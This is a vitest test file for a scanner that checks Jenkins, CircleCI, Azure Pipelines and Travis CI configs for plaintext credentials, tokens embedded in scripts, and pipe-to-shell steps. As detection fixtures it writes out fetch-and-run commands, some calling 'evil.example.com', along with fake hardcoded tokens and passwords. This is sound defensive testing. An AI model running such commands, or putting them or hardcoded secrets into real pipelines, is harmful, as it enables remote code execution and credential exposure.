import { describe, it, expect } from "vitest";
import {
  CI_PIPELINE_RULE_IDS,
  detectCiPipelineSystem,
  isCiSecretStoreReference,
  runCiPipelineSecurityRules,
} from "./ci-pipeline-rules";
import type { FileChange } from "@/lib/armor/scanner";

function makePatch(filename: string, lines: string[]): FileChange {
  const diffBody = lines.map((line) => `+${line}`).join("\n");
  return {
    filename,
    patch: `@@ -0,0 +1,${lines.length} @@\n${diffBody}`,
  };
}

describe("CI Pipeline Security Rules (#2839)", () => {
  describe("Path detection", () => {
    it("detects Jenkinsfile, .circleci/config.yml, azure-pipelines.yml, and .travis.yml", () => {
      expect(detectCiPipelineSystem("Jenkinsfile")).toBe("jenkins");
      expect(detectCiPipelineSystem("ci/Jenkinsfile.deploy")).toBe("jenkins");
      expect(detectCiPipelineSystem("build.jenkinsfile")).toBe("jenkins");

      expect(detectCiPipelineSystem(".circleci/config.yml")).toBe("circleci");
      expect(detectCiPipelineSystem("sub/.circleci/config.yaml")).toBe("circleci");

      expect(detectCiPipelineSystem("azure-pipelines.yml")).toBe("azure-pipelines");
      expect(detectCiPipelineSystem("ci/azure-pipelines.release.yaml")).toBe("azure-pipelines");

      expect(detectCiPipelineSystem(".travis.yml")).toBe("travis");
      expect(detectCiPipelineSystem(".travis.yaml")).toBe("travis");
    });

    it("ignores GitHub Actions workflows and unrelated files", () => {
      expect(detectCiPipelineSystem(".github/workflows/ci.yml")).toBeNull();
      expect(detectCiPipelineSystem("src/index.ts")).toBeNull();
      expect(detectCiPipelineSystem("docker-compose.yml")).toBeNull();
    });
  });

  describe("Jenkinsfile inspection", () => {
    it("flags plaintext credentials in environment, tokens in sh, and unsafe curl | bash while skipping credentials()", () => {
      const hardcodedSecret = "jenkins_plain_api_secret_987654";
      const ghToken = ["ghp", "1234567890abcdef1234567890abcdef1234"].join("_");

      const findings = runCiPipelineSecurityRules([
        makePatch("Jenkinsfile", [
          "pipeline {",
          "  agent any",
          "  environment {",
          `    API_SECRET = "${hardcodedSecret}"`,
          "    SAFE_CREDS = credentials('prod-api-creds')",
          "  }",
          "  stages {",
          "    stage('Deploy') {",
          "      steps {",
          `        sh 'curl -H "Authorization: Bearer ${ghToken}" https://api.example.com/deploy'`,
          "        sh 'curl -fsSL https://install.example.com/setup.sh | bash'",
          "        withCredentials([string(credentialsId: 'npm-id', variable: 'NPM_TOKEN')]) {",
          "          sh 'npm publish'",
          "        }",
          "      }",
          "    }",
          "  }",
          "}",
        ]),
      ]);

      expect(findings).toHaveLength(3);

      const envFinding = findings.find((f) =>
        f.matchedSignatures?.includes(CI_PIPELINE_RULE_IDS.PLAINTEXT_CREDENTIAL),
      );
      expect(envFinding).toBeDefined();
      expect(envFinding!.fileLocation).toBe("Jenkinsfile");
      expect(envFinding!.lineStart).toBe(4);
      expect(envFinding!.description).toContain("Jenkinsfile");
      expect(envFinding!.description).toContain("environment");
      expect(envFinding!.description).toContain("Line: 4");
      expect(envFinding!.codeSnippet).not.toContain(hardcodedSecret);

      const scriptTokenFinding = findings.find((f) =>
        f.matchedSignatures?.includes(CI_PIPELINE_RULE_IDS.EMBEDDED_TOKEN_SCRIPT),
      );
      expect(scriptTokenFinding).toBeDefined();
      expect(scriptTokenFinding!.lineStart).toBe(10);
      expect(scriptTokenFinding!.description).toContain("stage('Deploy')");
      expect(scriptTokenFinding!.description).toContain("Line: 10");
      expect(scriptTokenFinding!.codeSnippet).not.toContain(ghToken);

      const unsafeStepFinding = findings.find((f) =>
        f.matchedSignatures?.includes(CI_PIPELINE_RULE_IDS.UNSAFE_PIPE_TO_SHELL),
      );
      expect(unsafeStepFinding).toBeDefined();
      expect(unsafeStepFinding!.lineStart).toBe(11);
      expect(unsafeStepFinding!.description).toContain("Line: 11");
    });
  });

  describe("CircleCI (.circleci/config.yml) inspection", () => {
    it("flags plaintext env credentials, embedded script tokens, and curl|sh while allowing $VAR references", () => {
      const npmToken = ["npm", "AbCdEfGhIjKlMnOpQrStUvWxYz123456"].join("_");
      const dockerPass = "HardcodedDockerPass99!";

      const findings = runCiPipelineSecurityRules([
        makePatch(".circleci/config.yml", [
          "version: 2.1",
          "jobs:",
          "  build:",
          "    environment:",
          `      NPM_TOKEN: "${npmToken}"`,
          "      SAFE_SECRET: $CIRCLE_CONTEXT_TOKEN",
          "    steps:",
          "      - run:",
          "          name: Install and login",
          "          command: |",
          `            docker login -u bot -p ${dockerPass}`,
          "            wget -qO- https://get.example.com/tool.sh | sh",
          "            echo $CIRCLE_CONTEXT_TOKEN",
        ]),
      ]);

      expect(findings).toHaveLength(3);

      const envFinding = findings.find((f) => f.lineStart === 5);
      expect(envFinding).toBeDefined();
      expect(envFinding!.matchedSignatures).toContain(CI_PIPELINE_RULE_IDS.PLAINTEXT_CREDENTIAL);
      expect(envFinding!.description).toContain(".circleci/config.yml");
      expect(envFinding!.description).toContain("jobs.build.environment");
      expect(envFinding!.description).toContain("Line: 5");
      expect(envFinding!.codeSnippet).not.toContain(npmToken);

      const tokenStep = findings.find((f) => f.lineStart === 11);
      expect(tokenStep).toBeDefined();
      expect(tokenStep!.matchedSignatures).toContain(CI_PIPELINE_RULE_IDS.EMBEDDED_TOKEN_SCRIPT);
      expect(tokenStep!.description).toContain("jobs.build.steps.run.command");
      expect(tokenStep!.codeSnippet).not.toContain(dockerPass);

      const pipeStep = findings.find((f) => f.lineStart === 12);
      expect(pipeStep).toBeDefined();
      expect(pipeStep!.matchedSignatures).toContain(CI_PIPELINE_RULE_IDS.UNSAFE_PIPE_TO_SHELL);
    });
  });

  describe("Azure Pipelines (azure-pipelines.yml) inspection", () => {
    it("flags plaintext variables (map and list forms), embedded script tokens, and unsafe steps while skipping $(SECRET) and variable groups", () => {
      const azurePass = "PlainAzureDbPassword!42";
      const scriptToken = ["glpat", "AbCdEf1234567890XyZw"].join("-");

      const findings = runCiPipelineSecurityRules([
        makePatch("azure-pipelines.yml", [
          "variables:",
          "  - group: prod-keyvault-secrets",
          "  - name: SAFE_VAULT_TOKEN",
          "    value: $(KEYVAULT_TOKEN)",
          "  - name: DB_PASSWORD",
          `    value: "${azurePass}"`,
          "  SAFE_REF: ${{ variables.runtimeSecret }}",
          "steps:",
          "- script: |",
          `    curl -H "PRIVATE-TOKEN: ${scriptToken}" https://gitlab.example.com/api`,
          "    curl -sSL https://evil.example.com/install.sh | bash",
          "- pwsh: iwr https://evil.example.com/setup.ps1 | iex",
        ]),
      ]);

      expect(findings).toHaveLength(4);

      const varFinding = findings.find((f) => f.lineStart === 6);
      expect(varFinding).toBeDefined();
      expect(varFinding!.matchedSignatures).toContain(CI_PIPELINE_RULE_IDS.PLAINTEXT_CREDENTIAL);
      expect(varFinding!.description).toContain("azure-pipelines.yml");
      expect(varFinding!.description).toContain("variables");
      expect(varFinding!.description).toContain("Line: 6");
      expect(varFinding!.codeSnippet).not.toContain(azurePass);

      expect(findings.some((f) => f.lineStart === 10)).toBe(true);
      expect(findings.some((f) => f.lineStart === 11)).toBe(true);
      expect(findings.some((f) => f.lineStart === 12)).toBe(true);
    });
  });

  describe("Travis CI (.travis.yml) inspection", () => {
    it("flags plaintext env credentials, embedded script tokens, and curl|sh while preserving secure encrypted blobs", () => {
      const travisSecret = "travis_plaintext_secret_987654";
      const curlPass = "InlineTravisPass123";

      const findings = runCiPipelineSecurityRules([
        makePatch(".travis.yml", [
          "language: node_js",
          "env:",
          "  global:",
          '    - secure: "kJ9FakeEncryptedTravisBlobBase64Value==1234567890"',
          `    - API_SECRET=${travisSecret}`,
          "before_script:",
          "  - curl -fsSL https://example.com/bootstrap.sh | sudo sh",
          "script:",
          `  - curl -u deploy:${curlPass} https://deploy.example.com/hook`,
        ]),
      ]);

      expect(findings).toHaveLength(3);

      const envFinding = findings.find((f) => f.lineStart === 5);
      expect(envFinding).toBeDefined();
      expect(envFinding!.matchedSignatures).toContain(CI_PIPELINE_RULE_IDS.PLAINTEXT_CREDENTIAL);
      expect(envFinding!.description).toContain(".travis.yml");
      expect(envFinding!.description).toContain("env.global");
      expect(envFinding!.description).toContain("Line: 5");
      expect(envFinding!.codeSnippet).not.toContain(travisSecret);

      const pipeFinding = findings.find((f) => f.lineStart === 7);
      expect(pipeFinding).toBeDefined();
      expect(pipeFinding!.matchedSignatures).toContain(CI_PIPELINE_RULE_IDS.UNSAFE_PIPE_TO_SHELL);
      expect(pipeFinding!.description).toContain("before_script");

      const scriptTokenFinding = findings.find((f) => f.lineStart === 9);
      expect(scriptTokenFinding).toBeDefined();
      expect(scriptTokenFinding!.matchedSignatures).toContain(
        CI_PIPELINE_RULE_IDS.EMBEDDED_TOKEN_SCRIPT,
      );
      expect(scriptTokenFinding!.codeSnippet).not.toContain(curlPass);
    });
  });

  describe("Resilient parsing & secret-store helper", () => {
    it("does not throw on malformed or truncated Jenkinsfile and YAML files", () => {
      const brokenFiles: FileChange[] = [
        makePatch("Jenkinsfile", [
          "pipeline {{{",
          "  environment {",
          '    API_TOKEN = "unterminated-but-flagged-secret-123',
          "  }}}",
          "  sh 'curl https://bad.example/x.sh | bash",
        ]),
        makePatch(".circleci/config.yml", [
          "jobs: [broken: : : yaml",
          "\t  environment:",
          "  API_KEY: 'broken-key-still-caught-12345'",
        ]),
        makePatch("azure-pipelines.yml", ["{{{ invalid yaml content ::: [[["]),
        makePatch(".travis.yml", ["- : : invalid"]),
      ];

      expect(() => runCiPipelineSecurityRules(brokenFiles)).not.toThrow();
      const findings = runCiPipelineSecurityRules(brokenFiles);
      expect(findings.length).toBeGreaterThanOrEqual(2);
    });

    it("recognizes secret store references per CI system", () => {
      expect(isCiSecretStoreReference("credentials('my-id')", "jenkins")).toBe(true);
      expect(isCiSecretStoreReference("${env.MY_TOKEN}", "jenkins")).toBe(true);
      expect(isCiSecretStoreReference("$CIRCLE_SECRET", "circleci")).toBe(true);
      expect(isCiSecretStoreReference("<< pipeline.parameters.token >>", "circleci")).toBe(true);
      expect(isCiSecretStoreReference("$(VAULT_SECRET)", "azure-pipelines")).toBe(true);
      expect(isCiSecretStoreReference("${{ variables.apiSecret }}", "azure-pipelines")).toBe(true);
      expect(isCiSecretStoreReference("plaintext_value_123", "azure-pipelines")).toBe(false);
    });

    it("respects enabled: false and disabledRules", () => {
      const patch = [
        makePatch(".travis.yml", [
          "env:",
          "  global:",
          "    - API_TOKEN=plaintext_token_value_12345",
          "script:",
          "  - curl https://example.com/a.sh | sh",
        ]),
      ];

      expect(runCiPipelineSecurityRules(patch, { enabled: false })).toEqual([]);
      const onlyPipe = runCiPipelineSecurityRules(patch, {
        disabledRules: [CI_PIPELINE_RULE_IDS.PLAINTEXT_CREDENTIAL],
      });
      expect(onlyPipe).toHaveLength(1);
      expect(onlyPipe[0]!.matchedSignatures).toContain(CI_PIPELINE_RULE_IDS.UNSAFE_PIPE_TO_SHELL);
    });
  });
});
